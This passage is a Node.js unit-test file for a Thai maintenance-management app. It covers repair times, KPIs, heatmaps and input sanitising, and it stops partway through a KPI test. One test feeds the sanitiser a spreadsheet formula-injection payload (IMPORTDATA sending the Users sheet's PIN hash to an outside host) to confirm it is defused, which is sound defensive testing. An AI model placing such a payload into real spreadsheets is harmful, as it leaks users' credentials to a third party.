/*! Free CMMS for poor engineers — https://github.com/twnote05/Free-CMMS-For-poor-Engineer
 *  Required Notice: Copyright 2026 IE จอมขี้เกียจ
 *  PolyForm Noncommercial 1.0.0 — ห้ามใช้เชิงพาณิชย์ · ดู LICENSE.md
 */
/* ตรวจ logic ที่ไม่ trivial ใน gas/app.html: เวลาซ่อม, ซ่อมซ้ำ, KPI, Heatmap, Export
   รัน: node test.js                                                        */
const PENDING = [];            /* ทดสอบแบบ async ใส่ที่นี่ แล้วรอครบก่อนพิมพ์ OK */
const fs = require("fs"), vm = require("vm"), assert = require("assert");

/* querySelector คืน null = "ไม่มี DOM" ซึ่งเป็นเงื่อนไขจริงของการรันนอกเบราว์เซอร์
   ฟังก์ชันที่อ่านค่าจากช่องบนหน้าจอต้องทนกับกรณีนี้ได้ ไม่ใช่โยน error */
const sandbox = { document: { addEventListener() {}, querySelector: () => null },
                  window: {}, console,
                  location: { href: "https://example.test/exec" } };
vm.runInNewContext(
  fs.readFileSync("gas/app.html", "utf8")
    .replace(/^\s*<script>/, "").replace(/<\/script>\s*$/, "") +
  "\nthis.setTickets = (v) => { tickets = v };" +
  "\nthis.fns = { fmtDuration, hoursBetween, elapsedHours," +
  "              findRepeats, machineStats, kpiSummary, heatData, heatColor, STATUS," +
  "              repeatByCount, riskLevel, legacyStatus, wrenchHours, waitHours, sheet1Rows, SHEET1_HEADERS, aiCsv," +
  "              ymd, lineText, symptom, median, needsMachine, nameList, hasName," +
  "              notifItems, backLate, live, isDead, workloadRows, dayOffKind, kpiDrill," +
  "              overlapHours, stopSpan, breakdownSpan, periodWindow, isProductionStop," +
  "              techScore, TECH_MIN_N, waitedOutside, loggedWell, techDrill," +
  "              techTotal, TECH_WEIGHT_DEFAULT, TECH_INVERTED, KPI_PICK, ROLE_KPI, TS_COL," +
  "              stationMachines, isMyMachine, myStation, ticketScope, dtLocal, openTicketsOf, getPM, kzSuggest, kzMonthsOf, engGoalFormHtml, engMeasFormHtml, ENG, kzSpark, engProposalHtml, engKzHtml, engNavCount, findRepeatsCause, restoreKept, keepSave, KEEP_KEY, TOKEN_KEY, slideRows, slidePages, slideWrap, SLIDE_COLS, SLIDE_W, SLIDE_M, statsCols, STAT_SAVE, renderPmPending };\n  this.setPmCaches = (a, b) => { pmCache = a; pmPlanCache = b };" +
  "\nthis.setME = (v) => { ME = v };" +
  "\nthis.setPmCal = (v) => { pmCal = v };" +
  "\nthis.setMachines = (v) => { MACHINES = v };" +
  "\nthis.kpiFns = { xlCell, kpiOpenAt, kpiReportEdits, kpiPatchPackage, kpiBuildXlsx, KPI_SHEETS, findRepeatsCause, kpiVerdict, kpiNoteLines, kpiNoteMissing, kpiWrap };",
  sandbox
);
const { fmtDuration, hoursBetween, elapsedHours,
        findRepeats, machineStats, kpiSummary, heatData, heatColor, STATUS,
        repeatByCount, riskLevel, legacyStatus, wrenchHours, waitHours, sheet1Rows, SHEET1_HEADERS, aiCsv,
        ymd, lineText, symptom, median, needsMachine, nameList, hasName,
        notifItems, backLate, live, isDead, workloadRows, dayOffKind, kpiDrill,
        overlapHours, stopSpan, breakdownSpan, periodWindow, isProductionStop,
        techScore, TECH_MIN_N, waitedOutside, loggedWell, techDrill,
        techTotal, TECH_WEIGHT_DEFAULT, TECH_INVERTED, KPI_PICK,
        ROLE_KPI, TS_COL, stationMachines, isMyMachine, myStation,
        ticketScope, dtLocal, openTicketsOf, getPM, kzSuggest, kzMonthsOf, engGoalFormHtml, engMeasFormHtml, ENG, kzSpark, engProposalHtml, engKzHtml, engNavCount, findRepeatsCause, restoreKept, keepSave, KEEP_KEY, TOKEN_KEY, slideRows, slidePages, slideWrap, SLIDE_COLS, SLIDE_W, SLIDE_M, statsCols, STAT_SAVE,
        renderPmPending } = sandbox.fns;

/* ═══ สมุดเครื่องจักร: คอลัมน์ "ใบค้าง" ═══
   นับเฉพาะใบที่ยังไม่จบจริง ๆ ถ้านับใบที่ปิดหรือยกเลิกไปแล้วด้วย
   หน้าจอจะบอกว่าเครื่องมีงานค้างตลอดกาล แล้วคนจะเลิกเชื่อตัวเลขนี้ทั้งคอลัมน์ */
{
  sandbox.setTickets([
    { ticket_id: "MT-1", machine_name: "Cut-Slot 2", status: STATUS.REPAIR },
    { ticket_id: "MT-2", machine_name: "Cut-Slot 2", status: STATUS.WAIT },
    { ticket_id: "MT-3", machine_name: "Cut-Slot 2", status: STATUS.DONE },    // ปิดแล้ว
    { ticket_id: "MT-4", machine_name: "Cut-Slot 2", status: STATUS.CANCEL },  // ยกเลิกแล้ว
    { ticket_id: "MT-5", machine_name: "UV 2",       status: STATUS.OUT },
  ]);
  assert.deepStrictEqual(openTicketsOf("Cut-Slot 2").map((t) => t.ticket_id), ["MT-1", "MT-2"]);
  assert.strictEqual(openTicketsOf("UV 2").length, 1);
  assert.strictEqual(openTicketsOf("เครื่องที่ไม่มีใบเลย").length, 0);
  sandbox.setTickets([]);
}

/* ═══ ตัวเสนอรหัสสาเหตุ (suggestCause_ ใน Code.gs) ═══
   ใช้กับหน้าไล่ติดรหัสย้อนหลัง — เสนอเท่านั้น คนกดยืนยันทุกใบ
   เคสทดสอบเอามาจากข้อความจริงในระบบ ไม่ได้แต่งขึ้นเอง
   ลำดับใน CAUSE_HINTS สำคัญ ตัวแรกที่เจอชนะ สลับลำดับแล้วผลเปลี่ยนเงียบ ๆ */
{
  const gas = fs.readFileSync("gas/Code.gs", "utf8");
  const hints = gas.match(/var CAUSE_HINTS = \[[\s\S]*?\n\];/);
  const fn = gas.match(/function suggestCause_\(text\) \{[\s\S]*?\n\}/);
  assert.ok(hints && fn, "หา CAUSE_HINTS / suggestCause_ ไม่เจอ");
  const CAUSE_HINTS = eval(hints[0].replace("var CAUSE_HINTS = ", ""));
  const suggest = eval("(" + fn[0].replace("function suggestCause_", "function") + ")");
  const code = (t) => (suggest(t) || {}).code || null;

  assert.strictEqual(code("เบรกเกอร์ระเบิดของ hot mix"), "ระบบไฟฟ้า/คอนโทรล");
  assert.strictEqual(code("คาดว่าแมคเนติคเสีย"), "ระบบไฟฟ้า/คอนโทรล");
  assert.strictEqual(code("เปลี่ยนลูกปืนฝั่งขับ"), "ลูกปืน/แบริ่ง");
  assert.strictEqual(code("ตั้งอะลายเม้นชุดพาชิ้นงาน"), "ตั้งค่า/ใช้งานผิดวิธี");
  // งานที่ไม่ใช่เครื่องจักร ต้องไม่ถูกยัดรหัสมั่ว — เดาไม่ได้ก็ต้องตอบว่าเดาไม่ได้
  assert.strictEqual(code("ฝาชักโครกห้องน้ำหญิงชำรุด"), null);
  assert.strictEqual(code(""), null);
  assert.strictEqual(code(null), null);
  // ทุกรหัสที่เสนอได้ ต้องมีอยู่จริงในรายการตั้งต้น ไม่งั้นเสนอแล้ว server ปฏิเสธ
  const defaults = gas.match(/var CAUSE_CODES_DEFAULT = \[[\s\S]*?\n\];/)[0]
    .replace("var CAUSE_CODES_DEFAULT = ", "");
  const codes = eval(defaults);
  for (const [c] of CAUSE_HINTS) assert.ok(codes.includes(c), "รหัสไม่อยู่ในรายการ: " + c);
}

/* ═══ กฎกันปลดเครื่องก่อนเวลา (isDownTicket_ ใน Code.gs) ═══
   ตรวจรับใบหนึ่งผ่าน ไม่ได้แปลว่าทุกเรื่องที่ทำให้เครื่องหยุดจบแล้ว
   ถ้าปลดให้เดินทั้งที่ยังมีใบอื่นค้าง สมุดเครื่องจักรจะบอกว่าเครื่องเดินอยู่ทั้งที่ยังซ่อมไม่เสร็จ
   ผิดแบบที่ไม่มีใครจับได้ เพราะหน้าจอดูปกติทุกอย่าง */
{
  const gas = fs.readFileSync("gas/Code.gs", "utf8");
  const m = gas.match(/function isDownTicket_\(t, machine, exceptId\) \{[\s\S]*?\n\}/);
  assert.ok(m, "หา isDownTicket_ ใน Code.gs ไม่เจอ");
  const MACHINE_DOWN_YES = "หยุดเดิน";
  const STATUS_DONE = "ซ่อมเสร็จสมบูรณ์", STATUS_CANCEL = "ยกเลิก";
  const isDown = eval("(" + m[0].replace("function isDownTicket_", "function") + ")");

  const T = (id, machine, down, status) =>
    ({ ticket_id: id, machine_name: machine, machine_down: down, status });

  // ใบอื่นที่ยังไม่จบและบอกว่าเครื่องหยุด = ยังปลดไม่ได้
  assert.strictEqual(isDown(T("MT-2", "UV 1", "หยุดเดิน", "กำลังซ่อม"), "UV 1", "MT-1"), true);
  // ใบที่กำลังตรวจรับอยู่เอง ต้องไม่นับตัวเอง ไม่งั้นจะไม่มีวันปลดได้เลยสักครั้ง
  assert.strictEqual(isDown(T("MT-1", "UV 1", "หยุดเดิน", "กำลังซ่อม"), "UV 1", "MT-1"), false);
  // ปิดหรือยกเลิกไปแล้ว ไม่ใช่เหตุให้เครื่องหยุดอีกต่อไป
  assert.strictEqual(isDown(T("MT-3", "UV 1", "หยุดเดิน", STATUS_DONE), "UV 1", "MT-1"), false);
  assert.strictEqual(isDown(T("MT-4", "UV 1", "หยุดเดิน", STATUS_CANCEL), "UV 1", "MT-1"), false);
  // ใบที่บอกว่าเครื่องยังเดินได้ ไม่ขวางการปลด
  assert.strictEqual(isDown(T("MT-5", "UV 1", "เดินต่อได้", "กำลังซ่อม"), "UV 1", "MT-1"), false);
  // ใบเก่าที่ยังไม่มีคอลัมน์นี้ (ค่าว่าง) ก็ไม่ขวาง
  assert.strictEqual(isDown(T("MT-6", "UV 1", "", "กำลังซ่อม"), "UV 1", "MT-1"), false);
  // คนละเครื่องไม่เกี่ยวกัน
  assert.strictEqual(isDown(T("MT-7", "UV 2", "หยุดเดิน", "กำลังซ่อม"), "UV 1", "MT-1"), false);
}

/* ═══ กันสูตรหลุดลงชีต (deFormula_ ใน Code.gs) ═══
   หน้าแจ้งซ่อมไม่ต้องล็อกอิน ถ้าสตริงที่ขึ้นต้นด้วย = ถูกเขียนลงชีตดิบ ๆ
   มันกลายเป็นสูตรที่รันด้วยสิทธิ์เจ้าของไฟล์ แล้วอ่าน PIN hash ในชีต Users ส่งออกได้ */
{
  const gas = fs.readFileSync("gas/Code.gs", "utf8");
  const m = gas.match(/function deFormula_\(v\) \{[\s\S]*?\n\}/);
  assert.ok(m, "หา deFormula_ ใน Code.gs ไม่เจอ");
  const deFormula_ = eval("(" + m[0].replace("function deFormula_", "function") + ")");

  assert.strictEqual(deFormula_('=IMPORTDATA("https://x/?a="&Users!E2)'),
                     '\'=IMPORTDATA("https://x/?a="&Users!E2)');
  assert.strictEqual(deFormula_("+1+1"), "'+1+1");
  assert.strictEqual(deFormula_("@sum"), "'@sum");
  // ข้อความปกติต้องไม่ถูกแตะ ไม่งั้น ' จะไปเกาะหน้าทุกใบ
  assert.strictEqual(deFormula_("เบรกเกอร์ระเบิดของ hot mix"), "เบรกเกอร์ระเบิดของ hot mix");
  // จงใจไม่ดัก "-" เพราะช่างขึ้นต้นบรรทัดด้วย - เป็นปกติเวลาไล่รายการที่ทำ
  assert.strictEqual(deFormula_("-เปลี่ยนลูกปืน -ทำความสะอาด"), "-เปลี่ยนลูกปืน -ทำความสะอาด");
  assert.strictEqual(deFormula_(""), "");
  assert.strictEqual(deFormula_(null), null);
  assert.strictEqual(deFormula_(123), 123);          // ตัวเลขกับ Date ต้องผ่านไปทั้งก้อน
}

/* ═══ ช่องลงเวลาย้อนหลัง ═══
   <input type="datetime-local"> อ่าน/เขียนเป็นเวลาท้องถิ่น ส่วนค่าในใบเป็น ISO (UTC)
   ถ้าลืมหักออฟเซ็ต เวลาจะเลื่อนไป 7 ชม. ทุกครั้งที่เปิดใบมาแก้ — เงียบและสะสม */
{
  const d = new Date(2026, 9, 8, 14, 35);                 // 8 ต.ค. 2026 14:35 เวลาท้องถิ่น
  assert.strictEqual(dtLocal(d.toISOString()), "2026-10-08T14:35");
  // ค่าที่ช่องคืนมา แปลงกลับเป็น ISO แล้วต้องได้นาทีเดิม ไม่งั้นแก้ครั้งเดียวเวลาเพี้ยน
  assert.strictEqual(new Date(dtLocal(d.toISOString())).getTime(), d.getTime());
  assert.strictEqual(dtLocal(""), "");
  assert.strictEqual(dtLocal(null), "");
  assert.strictEqual(dtLocal("ไม่ใช่วันที่"), "");        // ใบเก่าที่ช่องเวลาเป็นข้อความมั่ว

  /* saveBackdate ตัดสินว่า "ช่องนี้เปลี่ยนไหม" ด้วย raw === dtLocal(ค่าในใบ)
     จะถูกต้องก็ต่อเมื่อ dtLocal ของค่าที่ตัดวินาทีแล้ว ได้เท่าเดิม
     server ประทับเวลาด้วย new Date() ซึ่งมีวินาทีติดมา ถ้าเทียบคนละหน่วย
     ช่องที่ไม่ได้แตะจะถูกส่งทุกครั้ง แล้วได้แถว Audit ปลอม 14:03:27 → 14:03:00 */
  const stamped = new Date(2026, 9, 8, 14, 3, 27).toISOString();
  assert.strictEqual(dtLocal(stamped), "2026-10-08T14:03");
  assert.strictEqual(dtLocal(dtLocal(stamped)), dtLocal(stamped));
}

/* ═══ เวลา ═══ */
assert.strictEqual(fmtDuration(2.5), "2 ชม. 30 น.");
assert.strictEqual(fmtDuration(25), "1 วัน 1 ชม.");
assert.strictEqual(fmtDuration(0), "0 น.");
assert.strictEqual(fmtDuration(NaN), "");

assert.strictEqual(hoursBetween("2026-09-07T08:00:00Z", "2026-09-07T10:30:00Z"), 2.5);
assert.strictEqual(hoursBetween("2026-09-07T08:00:00Z", ""), null, "ยังไม่จบงาน = ไม่มีค่า");
assert.strictEqual(hoursBetween("2026-09-07T10:00:00Z", "2026-09-07T08:00:00Z"), null, "เวลาย้อนกลับ = ไม่นับ");

// งานค้างต้องนับถึง "ตอนนี้" ไม่ใช่คืน null
assert.strictEqual(
  elapsedHours({ created_at: "2026-09-07T00:00:00Z", completed_at: "" }, Date.parse("2026-09-08T00:00:00Z")),
  24, "งานที่ยังไม่ปิดต้องนับเวลาถึงปัจจุบัน");

/* ═══ ข้อมูลตัวอย่างสำหรับ analytics ═══ */
const mk = (id, machine, created, opt = {}) => ({
  ticket_id: id, machine_name: machine, created_at: created,
  description: "อาการ " + id, cost: 0, status: STATUS.WAIT,
  completed_at: "", reject_count: 0, ...opt,
});

const data = [
  mk("A1", "Cut Slot2", "2026-01-05T08:00:00Z", { status: STATUS.DONE, completed_at: "2026-01-05T18:00:00Z", cost: 1000 }),
  mk("A2", "Cut Slot2", "2026-01-20T08:00:00Z", { status: STATUS.DONE, completed_at: "2026-01-23T08:00:00Z", cost: 500 }),  // ซ้ำ 15 วัน
  mk("A3", "Cut Slot2", "2026-06-01T08:00:00Z", { status: STATUS.DONE, completed_at: "2026-06-01T12:00:00Z", cost: 200, reject_count: 1 }),
  mk("B1", "Die Cut",   "2026-03-10T08:00:00Z", { status: STATUS.REPAIR, cost: 300 }),
];

/* ═══ รายการซ่อมซ้ำ ═══ */
const r30 = findRepeats(data, 30);
assert.strictEqual(r30.length, 1, "ภายใน 30 วันต้องเจอคู่ซ้ำ 1 คู่");
assert.strictEqual(r30[0].machine, "Cut Slot2");
assert.strictEqual(r30[0].curr.ticket_id, "A2");
assert.strictEqual(r30[0].gapDays, 15);
assert.strictEqual(r30[0].cost, 1500, "ค่าใช้จ่ายต้องรวมทั้งสองใบ");

assert.strictEqual(findRepeats(data, 7).length, 0, "กรอบ 7 วันต้องไม่นับคู่ที่ห่าง 15 วัน");
assert.strictEqual(findRepeats(data, 200).length, 2, "กรอบกว้างต้องนับคู่ต่อเนื่องทั้งสองคู่");
// A3 ห่างจาก A2 132 วัน — ต้องไม่ถูกจับคู่ข้าม A2 กลับไปหา A1
assert.ok(findRepeats(data, 200).every((x) => x.prev.ticket_id !== "A1" || x.curr.ticket_id === "A2"));

/* ═══ สถิติรายเครื่อง ═══ */
const ms = machineStats(data, r30);
const cut = ms.find((s) => s.machine === "Cut Slot2");
assert.strictEqual(cut.count, 3);
assert.strictEqual(cut.cost, 1700);
assert.strictEqual(cut.repeat, 1);
assert.strictEqual(cut.downtime, 10 + 72 + 4);
assert.strictEqual(cut.mttr, (10 + 72 + 4) / 3);

const die = ms.find((s) => s.machine === "Die Cut");
assert.strictEqual(die.mttr, null, "เครื่องที่ยังไม่มีงานปิดต้องไม่มี MTTR (ไม่ใช่ 0)");
assert.strictEqual(die.downtime, 0);

/* ═══ KPI ═══ */
const k = kpiSummary(data, 24);
assert.strictEqual(k.total, 4);
assert.strictEqual(k.done, 3);
assert.strictEqual(k.open, 1);
assert.strictEqual(k.cost, 2000);
assert.strictEqual(k.costPerTicket, 500);
assert.strictEqual(k.onTime, 2, "ปิดใน 24 ชม. ได้ 2 ใบ (A1=10ชม., A3=4ชม.)");
assert.strictEqual(k.onTimeRate, 67);
assert.strictEqual(k.doneRate, 75);
assert.strictEqual(k.reworked, 1, "A3 ถูกส่งกลับแก้ไข 1 ครั้ง");
// ไม่มีใบไหนมีผลการตรวจรับ = ไม่รู้ผล ต้องเป็น null ไม่ใช่ 100% ที่หลอกผู้บริหาร
assert.strictEqual(k.firstTimeFix, null, "ยังไม่มีใบที่ตรวจรับ ต้องไม่รายงานตัวเลข");

const verifiedSet = [
  mk("V1", "Cut Slot2", "2026-01-05T08:00:00Z",
     { status: STATUS.DONE, completed_at: "2026-01-05T18:00:00Z", verification_status: "ผ่าน" }),
  mk("V2", "Cut Slot2", "2026-02-05T08:00:00Z",
     { status: STATUS.DONE, completed_at: "2026-02-05T18:00:00Z", verification_status: "ผ่าน" }),
  mk("V3", "Cut Slot2", "2026-03-05T08:00:00Z",
     { status: STATUS.DONE, completed_at: "2026-03-05T18:00:00Z", verification_status: "ผ่าน", reject_count: 1 }),
];
const kv = kpiSummary(verifiedSet, 24);
assert.strictEqual(kv.verified, 3);
assert.strictEqual(kv.firstTimeFix, 67, "ผ่านครั้งแรก 2 จาก 3 ใบที่ตรวจรับ");

/* ═══ มัธยฐาน — ข้อมูลซ่อมบำรุงมีตัวสุดโต่งเสมอ ═══ */
assert.strictEqual(k.costMedian, 400, "มัธยฐานนับเฉพาะใบที่มีค่าใช้จ่าย (200,300,500,1000)");
assert.strictEqual(k.paidCount, 4);
assert.ok(k.mttrMedian !== null && k.mttrMedian < k.mttr,
  "ใบ 72 ชม. ลากค่าเฉลี่ยขึ้น มัธยฐานต้องต่ำกว่า");
assert.strictEqual(kpiSummary([], 24).costMedian, null, "ไม่มีข้อมูลต้องเป็น null ไม่ใช่ 0");
assert.strictEqual(kpiSummary([], 24).mttrMedian, null);

assert.strictEqual(kpiSummary([], 24).mttr, null, "ชุดข้อมูลว่างต้องไม่หารศูนย์");
assert.strictEqual(kpiSummary([], 24).doneRate, 0);

/* ═══ Heatmap ═══ */
const hm = heatData(data, "machine");
assert.strictEqual(hm.cols.length, 12);
assert.strictEqual(hm.rows[0].label, "Cut Slot2", "แถวต้องเรียงจากเครื่องที่เสียมากสุด");
assert.strictEqual(hm.rows[0].cells[0], 2, "Cut Slot2 เสีย 2 ครั้งในเดือน ม.ค.");
assert.strictEqual(hm.rows[0].cells[5], 1, "และ 1 ครั้งในเดือน มิ.ย.");

const hw = heatData(data, "weekday");
assert.strictEqual(hw.rows.length, 7);
assert.strictEqual(hw.cols.length, 6);
assert.strictEqual(hw.rows.reduce((a, r) => a + r.cells.reduce((x, y) => x + y, 0), 0), 4,
  "ทุกใบต้องถูกนับลงช่องใดช่องหนึ่ง");

assert.strictEqual(heatColor(0, 10).bg, "#f8fafc", "ค่า 0 ต้องเป็นสีอ่อนสุด");
assert.notStrictEqual(heatColor(10, 10).bg, heatColor(1, 10).bg, "ค่าสูง/ต่ำต้องได้สีต่างกัน");

/* ═══ ความเข้ากันได้กับระบบ Excel เดิม ═══ */

// สถานะ: 4 สถานะใหม่ ต้อง map กลับเป็น 2 สถานะที่สูตร COUNTIFS เดิมใช้
assert.strictEqual(legacyStatus(STATUS.DONE), "ซ่อมแล้ว");
["รอซ่อม", "กำลังซ่อม", "รอฝ่ายผลิตตรวจสอบ"].forEach((st) =>
  assert.strictEqual(legacyStatus(st), "รอซ่อม", `${st} ต้องนับเป็นงานที่ยังไม่ปิด`));

// % ซ่อมซ้ำ แบบชีท "รายการซ่อมซ้ำ": นับ "เครื่อง" ที่แจ้ง >= 2 ครั้ง ไม่ใช่นับใบ
const rbc = repeatByCount(data);
assert.strictEqual(rbc.machines.length, 2, "มี 2 เครื่องที่ถูกแจ้งในรอบ");
assert.strictEqual(rbc.repeated.length, 1, "Cut Slot2 แจ้ง 3 ครั้ง = ซ่อมซ้ำ");
assert.strictEqual(rbc.repeated[0].machine, "Cut Slot2");
assert.strictEqual(rbc.rate, 50, "1 เครื่องจาก 2 เครื่อง = 50%");
assert.strictEqual(repeatByCount([]).rate, 0, "ไม่มีข้อมูลต้องไม่หารศูนย์");

// เกณฑ์ความเสี่ยงตามสูตร Heatmap!B (>=10 High Risk, >=5 Watch)
assert.strictEqual(riskLevel(10)[1], "🚨 High Risk");
assert.strictEqual(riskLevel(9)[1],  "⚠️ Watch");
assert.strictEqual(riskLevel(5)[1],  "⚠️ Watch");
assert.strictEqual(riskLevel(4)[1],  "✅ Normal");
assert.strictEqual(riskLevel(0)[1],  "✅ Normal");

/* ═══ สองไม้บรรทัดต้องไม่ปนกัน ═══
   "ช่างลงมือ" กับ "เครื่องรอ" ตอบคนละคำถาม ใบเดียวกันให้ค่าต่างกันได้หลายเท่า
   เดิมมีฟังก์ชันเดียวที่สลับไปมาตามว่าใบไหนมีข้อมูลอะไร แล้วบวกรวมเป็นก้อนเดียว */
{
  // ใบที่รออะไหล่: แจ้งวันที่ 5 เช้า ช่างลงมือวันที่ 6 เช้า เสร็จ 6 โมงเย็นวันเดียวกัน
  const slow = { created_at: "2026-01-05T08:00:00Z", started_at: "2026-01-06T08:00:00Z",
                 completed_at: "2026-01-06T18:00:00Z", repair_minutes: 600 };
  assert.strictEqual(wrenchHours(slow), 10, "ช่างลงมือ = เริ่มซ่อม→จบ");
  assert.strictEqual(waitHours(slow), 34, "เครื่องรอ = แจ้ง→จบ รวมเวลารออะไหล่ 24 ชม.");

  // ไม่เคยกดปุ่ม "เริ่มซ่อม" = ไม่รู้ว่าช่างลงมือนานแค่ไหน ต้องคืน null ไม่ใช่เดาเป็น 0
  const noStart = { created_at: "2026-01-05T08:00:00Z", completed_at: "2026-01-05T18:00:00Z" };
  assert.strictEqual(wrenchHours(noStart), null, "ไม่กดเริ่มซ่อม = ไม่รู้ ไม่ใช่ 0");
  assert.strictEqual(waitHours(noStart), 10, "แต่เวลาที่เครื่องรอยังคิดได้เสมอ");

  // "ใช้เวลา" ในชีตคือค่าที่ server คิดจาก เริ่มซ่อม→จบ ให้แล้ว ใช้ค่านั้นก่อน
  assert.strictEqual(
    wrenchHours({ created_at: "2026-01-05T08:00:00Z", completed_at: "2026-01-06T08:00:00Z", repair_minutes: 90 }),
    1.5);
  // ใบที่ยังไม่ปิดไม่มีทั้งสองค่า
  assert.strictEqual(waitHours({ created_at: "2026-01-05T08:00:00Z", completed_at: "" }), null);
}

// KPI ที่ยกมาจากระบบเดิม
const k2 = kpiSummary(data, 24, { workHours: 100, pmPlan: 20, pmDone: 19 });
assert.strictEqual(k2.pmRate, 95, "% การทำ PM = PM เสร็จ ÷ แผน PM");
/* %ซ่อมซ้ำ หัวเรื่องต้องเป็นสูตรของไฟล์ KPI Report (เคส ÷ ใบ) เพราะนั่นคือตัวที่ผู้ตรวจ ISO อ่าน
   ส่วนแบบนับเครื่องเก็บไว้เป็นอีกค่า เพราะตอบคนละคำถาม */
assert.strictEqual(k2.repeatCases, 1, "A2 ซ้ำกับ A1 ภายใน 30 วัน = 1 เคส");
assert.strictEqual(k2.repeatRate, 25, "1 เคส ÷ 4 ใบ = 25% (สูตรไฟล์ KPI)");
assert.strictEqual(k2.repeatMachineRate, 50, "1 จาก 2 เครื่องถูกแจ้งซ้ำ = 50% (นับเครื่อง)");
// กรอบวันแคบลงต้องได้เคสน้อยลง ไม่ใช่ค่าคงที่
assert.strictEqual(kpiSummary(data, 24, {}, 7).repeatCases, 0, "กรอบ 7 วันไม่นับคู่ที่ห่าง 15 วัน");
// ใบเดียวนับได้ครั้งเดียว ถึงจะถูกจับคู่ซ้ำหลายคู่
assert.ok(kpiSummary(data, 24, {}, 200).repeatCases <= data.length);
assert.ok(k2.breakdownRate > 0, "% Breakdown ต้องคำนวณได้เมื่อมีชั่วโมงทำงาน");
assert.strictEqual(kpiSummary(data, 24, {}).breakdownRate, null, "ไม่กรอกชั่วโมงทำงาน = ไม่แสดงผล ไม่ใช่ 0");
assert.strictEqual(kpiSummary(data, 24, {}).pmRate, null);

/* ═══ %Breakdown นับเฉพาะเครื่องจักรผลิต ═══
   ซ่อมปริ้นเตอร์หรือทาสีผนังไม่ใช่เวลาที่สายการผลิตหยุด ถ้านับรวมเข้าไป
   ตัวเลขจะสูงเกินจริงตลอด แล้วไม่มีใครเชื่อ KPI ตัวนี้อีกเลย */
{
  const mixed = [
    mk("M1", "Cut Slot2", "2026-01-05T08:00:00Z", { status: STATUS.DONE, completed_at: "2026-01-05T18:00:00Z" }),
    mk("M2", "พัดลมสำหรับคน Ext 1", "2026-01-06T08:00:00Z", { status: STATUS.DONE, completed_at: "2026-01-06T18:00:00Z" }),
    mk("M3", "", "2026-01-07T08:00:00Z", { status: STATUS.DONE, completed_at: "2026-01-07T18:00:00Z" }),
  ];
  // ยังไม่ได้โหลดทะเบียน = แยกไม่ออก ต้องนับทุกใบไปก่อน ไม่ใช่คืน 0% เงียบ ๆ
  assert.strictEqual(kpiSummary(mixed, 24, { workHours: 100 }).machineStops, 3);

  sandbox.setMachines([
    { name: "Cut Slot2", group: "เครื่องจักรหลัก" },
    { name: "พัดลมสำหรับคน Ext 1", group: "เครื่องใช้ไฟฟ้า" },
  ]);
  const kb = kpiSummary(mixed, 24, { workHours: 100 });
  assert.strictEqual(kb.machineStops, 1, "พัดลมกับงานอาคารต้องไม่ถูกนับเป็นเวลาที่การผลิตหยุด");
  assert.strictEqual(kb.machineDowntime, 10);
  assert.strictEqual(kb.breakdownRate, 10, "10 ชม. ÷ 100 ชม. = 10%");
  // เวลารวมของทุกใบยังนับหมด — คนละตัวกับตัวเศษของ %Breakdown
  assert.strictEqual(kb.downtime, 30);

  /* สองก้อนต้องใช้ตัวหารเดียวกันและต่างกันแค่ตัวเศษ
     ใบนี้ไม่มี started_at เลย "ช่างลงมือ" จึงเป็น 0 ชม. จาก 0 ใบ ไม่ใช่เท่ากับเครื่องรอ */
  assert.strictEqual(kb.machineHandsCount, 0, "ไม่มีใบไหนกดปุ่มเริ่มซ่อม");
  assert.strictEqual(kb.wrenchRate, 0);

  /* ═══ ใบที่แจ้งว่าเครื่องเดินต่อได้ ไม่ใช่เวลาที่สายการผลิตหยุด ═══
     ส่งใบมีดไปลับคมที่ร้านนอก ใบค้างสิบวันรอของกลับ แต่เครื่องเดินด้วยใบสำรองตลอด
     ของจริงเดือน ก.ย. 2569 ใบแบบนี้ดันตัวเศษขึ้นไปถึง 106 วัน */
  {
    const base = { status: STATUS.DONE, completed_at: "2026-01-05T18:00:00Z" };
    const run = [
      mk("D1", "Cut Slot2", "2026-01-05T08:00:00Z", { ...base, machine_down: "หยุดเดิน" }),
      mk("D2", "Cut Slot2", "2026-01-05T08:00:00Z", { ...base, machine_down: "เดินต่อได้" }),
    ];
    const kd = kpiSummary(run, 24, { workHours: 100 });
    assert.strictEqual(kd.machineStops, 1, 'ใบที่แจ้ง "เดินต่อได้" ต้องไม่ถูกนับเป็นเวลาหยุด');
    assert.strictEqual(kd.machineDowntime, 10, "เหลือเฉพาะใบที่หยุดจริง 10 ชม.");

    /* ค่าว่าง = ยังไม่มีใครระบุ ต้องนับไว้ก่อน ไม่ใช่ตัดทิ้ง
       ใบเก่า 347 ใบที่นำเข้ามาไม่มีค่านี้ ถ้าตีเป็นไม่นับ ตัวเลขจะร่วงเป็นศูนย์เงียบ ๆ */
    const blank = [mk("D3", "Cut Slot2", "2026-01-05T08:00:00Z", base)];
    assert.strictEqual(kpiSummary(blank, 24, { workHours: 100 }).machineStops, 1,
                       "ค่าว่างต้องถูกนับไว้ก่อน");
  }

  const withStart = mixed.map((t, i) => i === 0
    ? { ...t, started_at: "2026-01-05T16:00:00Z" }   // ลงมือ 2 ชม. สุดท้ายของ 10 ชม.
    : t);
  const kw = kpiSummary(withStart, 24, { workHours: 100 });
  assert.strictEqual(kw.machineDowntime, 10, "เครื่องยังรอ 10 ชม. เท่าเดิม");
  assert.strictEqual(kw.machineWrench, 2, "แต่ช่างลงมือแค่ 2 ชม.");
  assert.strictEqual(kw.breakdownRate, 10);
  assert.strictEqual(kw.wrenchRate, 2, "ช่องว่าง 8% คือเวลารอ ซึ่งเป็นคนละปัญหากับงานซ่อม");

  /* ═══ ตัวหารต้องคูณจำนวนเครื่องในทะเบียน ═══
     ตัวเศษรวมเวลาของทุกเครื่องเข้าด้วยกัน เครื่อง 5 ตัวพังพร้อมกันตัวละ 3 วัน
     ได้ตัวเศษ 15 วัน ทั้งที่ปฏิทินเดินไปแค่ 3 วัน หารด้วยชั่วโมงของเครื่องเดียว
     จะได้เปอร์เซ็นต์ทะลุ 100 ได้เรื่อย ๆ (ของจริงเคยขึ้น 409.4%) */
  sandbox.setMachines([
    { name: "Cut Slot2", group: "เครื่องจักรหลัก" },
    { name: "M-A", group: "เครื่องจักรหลัก" },
    { name: "M-B", group: "เครื่องจักรรอง" },
    { name: "พัดลมสำหรับคน Ext 1", group: "เครื่องใช้ไฟฟ้า" },
  ]);
  const kf = kpiSummary(mixed, 24, { workHours: 100 });
  assert.strictEqual(kf.fleet, 3, "นับเฉพาะเครื่องจักรหลัก/รอง ไม่รวมเครื่องใช้ไฟฟ้า");
  assert.strictEqual(kf.availHours, 300, "3 เครื่อง × 100 ชม.");
  assert.strictEqual(kf.machineDowntime, 10);
